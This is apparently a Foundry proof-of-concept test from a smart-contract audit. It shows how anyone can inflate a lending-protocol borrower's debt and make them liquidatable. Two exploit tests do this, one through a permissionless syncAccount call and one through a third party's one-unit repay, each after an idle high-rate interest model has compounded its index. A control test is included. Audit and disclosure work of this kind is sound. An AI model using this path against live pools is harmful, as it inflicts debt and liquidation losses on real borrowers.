// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.34;

import {Clones} from "@openzeppelin/contracts/proxy/Clones.sol";

import {PoCBase} from "./PoCBase.t.sol";
import {ComposedIRM} from "src/pool/irm/ComposedIRM.sol";
import {MultiInterestDebtToken} from "src/pool/debt/MultiInterestDebtToken.sol";
import {IPool} from "src/pool/interfaces/IPool.sol";

/// @notice S146 / S123 lead: a permissionless sync can move a borrower into an IRM whose stored borrow index is
///         far above `1e18`, and `_syncAccount`'s `ceil` restatement raises the debt by up to `newIndex / 1e18`
///         base units (the bound stated in S35/S146, described there as "slightly").
///
///         Every supported IRM compounds its index even while it holds zero debt
///         (`MultiInterestDebtToken._updateIrmBorrowIndex` runs for every supported IRM), so an active
///         high-rate IRM that sits idle accumulates a large index. `syncAccount` is permissionless (S106),
///         and `repay` triggers the same sync through `_burnDebt`, so neither needs the operator or the borrower.
contract SyncDebtJumpPoC is PoCBase {
    MultiInterestDebtToken internal debt;
    ComposedIRM internal irmB;

    function setUp() public override {
        super.setUp();
        // Alice supplies, Bob posts 10 WETH and borrows 15k USDC. Bob is assigned to the initial piecewise IRM.
        _supply(alice, usdcPool, 100_000e6);
        weth.mint(bob, 10e18);
        _depositCollateral(bob, wethPool, 10e18);
        _borrow(bob, usdcPool, 15_000e6);
        assertFalse(_isLiquidatable(bob));

        debt = MultiInterestDebtToken(usdcPool.debtToken());
    }

    /// @dev Deploys an `AlwaysApplicable` fixed-rate IRM whose only caller is the debt token.
    function _deployFixedIrm(uint256 rate) internal returns (ComposedIRM irm) {
        irm = ComposedIRM(Clones.clone(address(new ComposedIRM())));
        irm.initialize(
            address(debt),
            ComposedIRM.BorrowRateType.FIXED,
            abi.encode(rate),
            ComposedIRM.RetentionRateType.FIXED,
            abi.encode(uint256(0)),
            ComposedIRM.ConditionType.ALWAYS_APPLICABLE,
            "",
            operator,
            operator,
            operator,
            operator
        );
    }

    /// @dev Operator adds a 1,000 % IRR at the highest priority (a value S152 says is valid), then anyone pokes
    ///      `syncInterestRate` so the rate is written into storage. The IRM then compounds with zero debt.
    function _addIdleHighRateIrm(uint256 rate) internal {
        irmB = _deployFixedIrm(rate);
        vm.prank(operator);
        debt.addIrm(address(irmB), 0);
        usdcPool.syncInterestRate();
    }

    /// @dev Anyone can pull a borrower into the idle high-index IRM with one call and no funds.
    function test_permissionlessSyncInflatesDebtByNewIndex() public {
        _addIdleHighRateIrm(10e18); // 1,000 % APR
        _skip(3 * 365 days);

        uint256 debtBefore = usdcPool.debtOf(bob);
        assertFalse(_isLiquidatable(bob));

        vm.prank(carol);
        usdcPool.syncAccount(bob); // permissionless keeper entry point

        uint256 debtAfter = usdcPool.debtOf(bob);
        emit log_named_uint("debt before (USDC base units)", debtBefore);
        emit log_named_uint("debt after  (USDC base units)", debtAfter);
        emit log_named_uint("jump       (USDC base units)", debtAfter - debtBefore);

        // The jump is bounded by newIndex / 1e18 ~= e^(10 * 3) ~= 1.07e13 base units ($10.7m).
        assertGt(debtAfter - debtBefore, 1e12);
        assertTrue(_isLiquidatable(bob));
    }

    /// @dev A third party's 1-base-unit repayment triggers the same sync through `_burnDebt`. `LendingCore.repay`
    ///      does not check health because repayment is assumed monotone (S123), yet the debt can rise.
    function test_oneUnitThirdPartyRepayTriggersTheJump() public {
        _addIdleHighRateIrm(10e18);
        _skip(3 * 365 days);

        uint256 debtBefore = usdcPool.debtOf(bob);

        usdc.mint(carol, 1);
        vm.startPrank(carol);
        usdc.approve(address(usdcPool), 1);
        lendingCore.repay(IPool(address(usdcPool)), 1, bob); // no authorisation needed from bob
        vm.stopPrank();

        uint256 debtAfter = usdcPool.debtOf(bob);
        emit log_named_uint("1-wei repay: debt before", debtBefore);
        emit log_named_uint("1-wei repay: debt after ", debtAfter);

        assertGt(debtAfter, debtBefore * 100);
        assertTrue(_isLiquidatable(bob));
    }

    /// @dev Control: with a plausible 10 % rate the same move is dust, which is what S146 means by "slightly".
    function test_normalRateJumpIsDust() public {
        _addIdleHighRateIrm(0.1e18); // 10 % APR
        _skip(3 * 365 days);

        uint256 debtBefore = usdcPool.debtOf(bob);
        usdcPool.syncAccount(bob);
        uint256 debtAfter = usdcPool.debtOf(bob);

        emit log_named_uint("10%: debt before", debtBefore);
        emit log_named_uint("10%: debt after ", debtAfter);

        assertLe(debtAfter - debtBefore, 2);
        assertFalse(_isLiquidatable(bob));
    }
}
